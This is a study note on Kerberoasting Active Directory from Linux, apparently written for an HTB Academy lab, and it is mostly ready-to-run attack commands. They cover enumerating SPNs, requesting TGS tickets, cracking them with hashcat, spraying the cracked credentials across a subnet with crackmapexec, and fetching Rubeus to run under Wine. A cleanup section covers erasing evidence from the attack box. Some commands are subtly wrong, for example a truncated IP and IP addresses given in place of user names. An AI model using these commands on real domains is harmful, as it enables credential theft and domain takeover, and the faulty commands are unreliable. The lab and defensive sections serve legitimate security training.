# Kerberoasting from Linux — Active Directory Privilege Escalation & Lateral Movement
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You possess valid domain user credentials (cleartext, NTLM hash, or Kerberos ticket) and need to escalate privileges or pivot laterally by targeting Service Principal Names (SPNs).
>
> **FLOW:** ENUMERATE SPNs → REQUEST TGS TICKETS → EXTRACT HASHES → OFFLINE CRACKING (Hashcat) → CREDENTIAL VALIDATION → LATERAL MOVEMENT
>
> **PRIMARY CHECKS:** `GetUserSPNs.py` → `hashcat -m 13100` → `crackmapexec`
>
> **GOAL:** Obtain cleartext passwords for highly privileged service accounts (e.g., Domain Admins, SQL Admins, Backup Operators) to compromise the domain, bypassing account lockout policies.

---

## 🎯 OBJECTIVE

Exploit the Kerberos protocol's design by requesting Ticket-Granting Service (TGS) tickets for accounts with registered SPNs. Because these tickets are encrypted with the service account's NTLM hash, they can be safely extracted to an attacker-controlled machine and cracked offline. This technique is highly effective because service accounts often possess elevated privileges, weak passwords, and are exempt from standard password expiration policies.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Install Impacket Toolkit (Recommended Method)
git clone https://github.com/SecureAuthCorp/impacket.git
cd impacket
sudo python3 -m pip install .

# Verify Installation
GetUserSPNs.py -h

# Alternative Package Manager Installation
sudo apt install python3-impacket
```

## Manual

### SPN Enumeration & Analysis
```bash
# Basic SPN enumeration (prompts for password)
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend

# Using cleartext credentials
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend:Klmcargo2

# Using NTLM hash (Pass-the-Hash)
GetUserSPNs.py -dc-ip 172.5.5 -hashes aad3b435b51404eeaad3b435b51404ee:64f12cddaa88057e06a81b54e73b949b INLANEFREIGHT.LOCAL/forend

# Targeting a specific child domain
GetUserSPNs.py -target-domain LOGISTICS.INLANEFREIGHT.LOCAL -dc-ip 172.16.5.240 INLANEFREIGHT.LOCAL/forend
```

> [!CHECK]  
> **Key Indicators of High-Value Targets:**
> - **MemberOf:** Look for `CN=Domain Admins`, `CN=Backup Operators`, or `CN=Server Operators`.
> - **PasswordLastSet:** Accounts with `<never>` or dates years in the past are prime candidates.
> - **SPN Patterns:** `MSSQLSvc/`, `HTTP/`, `TERMSRV/`, `SAP/`, or `backupjob/`.

---

# 🧭 02 — DECISION TREE

```text
                     VALID DOMAIN CREDENTIALS OBTAINED
                          │
                          ▼
                 Run GetUserSPNs.py to enumerate SPNs
                          │
                          ▼
                 Are there high-value targets?
                 (Domain Admins, SQL, Backup, etc.)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Request specific   Request all tickets 
              TGS ticket         (Noisier, but thorough)
              (-request-user)    (-request)
                    │                 │
                    └────────┬────────┘
                             ▼
                 Extract Kerberos 5 TGS-REP 
                 etype 23 hash ($krb5tgs$23$...)
                             │
                             ▼
                 Offline Cracking (Hashcat -m 13100)
                             │
                             ▼
                 Password Cracked? 
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Validate with    Try advanced 
              CrackMapExec     cracking (rules/masks)
                    │
                    ▼
              Lateral Movement / Domain Compromise
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — TGS Ticket Extraction

> [!WHEN]  
> You have identified a target account with an SPN and want to extract its Kerberos ticket for offline cracking.

### EXPLOIT — Targeted Extraction (Stealthy)
```bash
# Request ticket for a specific high-value user
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend:Klmcargo2 -request-user sqldev

# Save the specific ticket to a file for cracking
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend:Klmcargo2 -request-user sqldev -outputfile sqldev_tgs.txt
```

### EXPLOIT — Bulk Extraction (Comprehensive)
```bash
# Request all available TGS tickets
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend:Klmcargo2 -request

# Save all tickets to a single file
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend:Klmcargo2 -request -outputfile all_tickets.txt
```

---

## Attack Vector 2 — Offline Password Cracking

> [!WHEN]  
> You have extracted the `$krb5tgs$23$...` hash and need to recover the cleartext password.

### EXPLOIT — Hashcat Optimization
```bash
# Standard cracking with Rockyou
hashcat -m 13100 sqldev_tgs.txt /usr/share/wordlists/rockyou.txt

# Advanced cracking with optimizations (OpenCL/CUDA)
hashcat -m 13100 sqldev_tgs.txt /usr/share/wordlists/rockyou.txt -O -w 3

# Rule-based attacks (e.g., best64 rules for common mutations)
hashcat -m 13100 sqldev_tgs.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Mask attacks for known corporate patterns (e.g., Password123)
hashcat -m 13100 sqldev_tgs.txt -a 3 ?u?l?l?l?l?l?d?d?d

# Resume a cracked session
hashcat -m 13100 sqldev_tgs.txt /usr/share/wordlists/rockyou.txt --restore

# Display cracked passwords
hashcat -m 13100 sqldev_tgs.txt --show
```

---

## Attack Vector 3 — Credential Validation & Lateral Movement

> [!WHEN]  
> Hashcat has successfully cracked the password, and you need to verify access and pivot.

### EXPLOIT
```bash
# Test SMB access and check for local admin (Pwn3d!)
crackmapexec smb 172.16.5.5 -u sqldev -p 'database!'

# Test Domain-wide access
crackmapexec smb 172.16.5.0/24 -u sqldev -p 'database!' | grep '\[+\]'

# Test WinRM access
crackmapexec winrm 172.16.5.5 -u sqldev -p 'database!'

# Test MSSQL access (if SPN indicates SQL Server)
crackmapexec mssql 172.16.5.5 -u sqldev -p 'database!'

# Test LDAP access for further enumeration
crackmapexec ldap 172.16.5.5 -u sqldev -p 'database!' --users
```

---

## Attack Vector 4 — Advanced & Alternative Techniques

> [!WHEN]  
> Standard methods are blocked, or you need to automate the process across complex trust boundaries.

### EXPLOIT — Cross-Domain Kerberoasting
```bash
# Target child domains or external forest trusts
GetUserSPNs.py -target-domain LOGISTICS.INLANEFREIGHT.LOCAL -dc-ip 172.16.5.240 INLANEFREIGHT.LOCAL/forend:Klmcargo2
```

### EXPLOIT — Rubeus via Wine (Linux)
```bash
# Install Wine
sudo apt install wine

# Download Rubeus
wget https://github.com/GhostPack/Rubeus/releases/download/2.0.2/Rubeus.exe

# Execute Kerberoasting and output in Hashcat format
wine Rubeus.exe kerberoast /domain:INLANEFREIGHT.LOCAL /dc:172.16.5.5 /creduser:forend /credpassword:Klmcargo2 /format:hashcat /outfile:tickets.txt
```

### EXPLOIT — CrackMapExec Integration
```bash
# Kerberoasting directly through CME
crackmapexec ldap 172.16.5.5 -u forend -p Klmcargo2 --kerberoasting kerberoast_output.txt
```

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Question 1: Retrieve and crack the SAPService TGS ticket.
```bash
# 1. Enumerate to find the exact SPN name
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend:Klmcargo2 | grep -i SAP

# 2. Request the specific ticket
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend:Klmcargo2 -request-user SAPService -outputfile sapservice.txt

# 3. Crack with Hashcat
hashcat -m 13100 sapservice.txt /usr/share/wordlists/rockyou.txt -O

# 4. Retrieve the cleartext password
hashcat -m 13100 sapservice.txt --show
```

### Lab Question 2: What powerful local group on the DC is the SAPService user a member of?
```bash
# Method 1: Check the initial GetUserSPNs.py output under the "MemberOf" column
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend:Klmcargo2 | grep -i SAPService

# Method 2: Query via LDAP with cracked credentials
crackmapexec ldap 172.16.5.5 -u SAPService -p '[CRACKED_PASSWORD]' --groups

# Method 3: Linux ldapsearch
ldapsearch -H ldap://172.16.5.5 -D "INLANEFREIGHT\forend" -w Klmcargo2 -b "DC=INLANEFREIGHT,DC=LOCAL" "(&(objectClass=user)(sAMAccountName=SAPService))" memberOf
```
> [!SUCCESS]  
> **Expected Answer Format:** `[Group Name]` (e.g., `Backup Operators`, `Server Operators`, or `Administrators`).

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Kerberoasting is inherently stealthy regarding account lockouts (no bad password attempts occur). However, generating a massive volume of TGS requests in a short timeframe can trigger behavioral alerts (Event ID 4769 spikes).

### Operational Cleanup
```bash
# 1. Remove local hash files to prevent forensic discovery on the attack box
rm -f sqldev_tgs.txt all_tickets.txt sapservice.txt

# 2. Clear Hashcat potfile if operational security requires it
rm -f ~/.hashcat/hashcat.potfile

# 3. If you used CME to dump or execute, ensure those artifacts are cleaned on the target
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
KERBEROASTING WORKFLOW
│
├── 1. OBTAIN CREDS
│    └── Valid domain user (cleartext, hash, or TGT)
│
├── 2. ENUMERATE SPNs
│    └── GetUserSPNs.py -dc-ip 172.16.5.25 DOMAIN/user:pass
│
├── 3. IDENTIFY TARGETS
│    └── Filter for: Domain Admins, SQL, Backup, old passwords
│
├── 4. EXTRACT TICKET
│    └── GetUserSPNs.py ... -request-user 172.16.5.25 -outputfile hash.txt
│
├── 5. CRACK OFFLINE
│    └── hashcat -m 13100 hash.txt rockyou.txt -O -w 3
│
├── 6. VALIDATE
│    └── crackmapexec smb ACADEMY-EA-DC01 -u 172.16.5.25 -p '<CRACKED>'
│
└── 7. PIVOT
     └── Lateral movement to owned systems
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Install Impacket** | `git clone https://github.com/SecureAuthCorp/impacket.git && cd impacket && sudo pip3 install .` |
| **Basic Enum** | `GetUserSPNs.py -dc-ip 172.16.5.25 DOMAIN/user:pass` |
| **Pass-the-Hash Enum** | `GetUserSPNs.py -dc-ip 172.16.5.25 -hashes LM:NT DOMAIN/user` |
| **Request All Tickets** | `GetUserSPNs.py -dc-ip 172.16.5.25 DOMAIN/user:pass -request -outputfile all.txt` |
| **Request Specific Ticket** | `GetUserSPNs.py -dc-ip 172.16.5.25 DOMAIN/user:pass -request-user 172.16.5.25 -outputfile target.txt` |
| **Hashcat Mode** | `hashcat -m 13100 <hash_file> /usr/share/wordlists/rockyou.txt -O -w 3` |
| **Show Cracked** | `hashcat -m 13100 <hash_file> --show` |
| **Validate Creds** | `crackmapexec smb 172.16.5.25 -u forend -p 'Klmcargo2'` |
| **CME Kerberoast** | `crackmapexec ldap 172.16.5.25 -u forend -p 'Klmcargo2' --kerberoasting out.txt` |
| **Common SPN Ports** | MSSQL: 1433, HTTP: 80/443, LDAP: 389/636, CIFS: 445, TERMSRV: 3389 |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **TGS Ticket Requests** | **Event ID 4769**: A Kerberos service ticket was requested. Look for `Ticket Encryption Type: 0x17` (RC4_HMAC) and high volumes from a single user. | Enforce **AES encryption** for Kerberos (disables RC4 extraction). Monitor for anomalous spikes in 4769 events. |
| **Privileged Service Accounts** | Service accounts with `MemberOf` containing `Domain Admins` or `Backup Operators`. | Implement **Principle of Least Privilege**. Service accounts should not be Domain Admins. |
| **Weak Service Passwords** | Accounts with `PasswordLastSet` > 365 days or `<never>`. | Enforce strong, complex passwords (25+ characters) for all service accounts. |
| **Automated Cracking** | N/A (Occurs off-network). | Use **Group Managed Service Accounts (gMSA)**. gMSAs use 240-byte random passwords that are computationally infeasible to crack. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "Kerberos is broken."**
> 
> The vulnerability is **the intersection of human convenience and administrative oversight: service accounts are granted excessive privileges, assigned weak, static passwords, and exempt from expiration policies, making their Kerberos tickets trivial to crack offline.**

> [!TLDR]  
> **1. Get valid domain creds → 2. Enumerate SPNs (`GetUserSPNs.py`) → 3. Target high-value accounts (`-request-user`) → 4. Crack offline (`hashcat -m 13100`) → 5. Validate and pivot (`crackmapexec`).**

> [!WARNING]  
> **Stealth is relative.** While Kerberoasting does not trigger account lockouts, requesting tickets for *every* SPN in a large domain will generate a massive, easily detectable spike in Event ID 4769 logs on the Domain Controller. **Always prioritize targeted extraction (`-request-user`) over bulk extraction (`-request`)** to maintain operational security. Furthermore, modern environments utilizing **gMSA (Group Managed Service Accounts)** are immune to this attack, as their passwords are 240-byte random values managed by the domain.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

